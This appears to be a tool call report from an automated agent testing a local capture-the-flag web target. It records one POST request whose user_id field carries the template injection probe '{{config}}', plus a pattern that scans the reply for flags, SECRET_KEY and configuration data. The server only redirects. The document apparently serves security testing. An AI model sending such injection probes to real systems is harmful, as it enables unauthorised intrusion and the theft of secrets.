# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-7
- **Call ID**: 3ENWkYwe9LoP4RtjemWYS2X0dbd

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: username=test&user_id={{config}}&password=test
redirect-times: 0
regexp-match: (49|flag\{|SECRET_KEY|Config|Traceback|TemplateSyntax|Error)
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32804/password/test
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32804/password/test)
[info] request packet (307 bytes):
POST /password/test HTTP/1.1
Host: 127.0.0.1:32804
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 54

username=test&user_id=%7B%7Bconfig%7D%7D&password=test
[info] remote 127.0.0.1:32804 is open
[info] dns: 118ns, connect: 212.807µs, server: 13.088484ms, total: 24.126746ms
[info] response: HTTP/1.1 302 FOUND (body size: 189)
[info] request packet [size:307] saved to /home/djx/yakit-projects/temp/http-request-3222833478.txt
[info] response packet [size:443] saved to /home/djx/yakit-projects/temp/http-response-765769165.txt
[info] response packet (443 bytes):
HTTP/1.1 302 FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Fri, 29 May 2026 01:54:10 GMT
Content-Type: text/html; charset=utf-8
Location: /
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 189

<!doctype html>
<html lang=en>
<title>Redirecting...</title>
<h1>Redirecting...</h1>
<p>You should be redirected automatically to the target URL: <a href="/">/</a>. If not, click the link.

[info] searching regexp pattern: (49|flag\{|SECRET_KEY|Config|Traceback|TemplateSyntax|Error)
``````````

## STDERR

(empty)
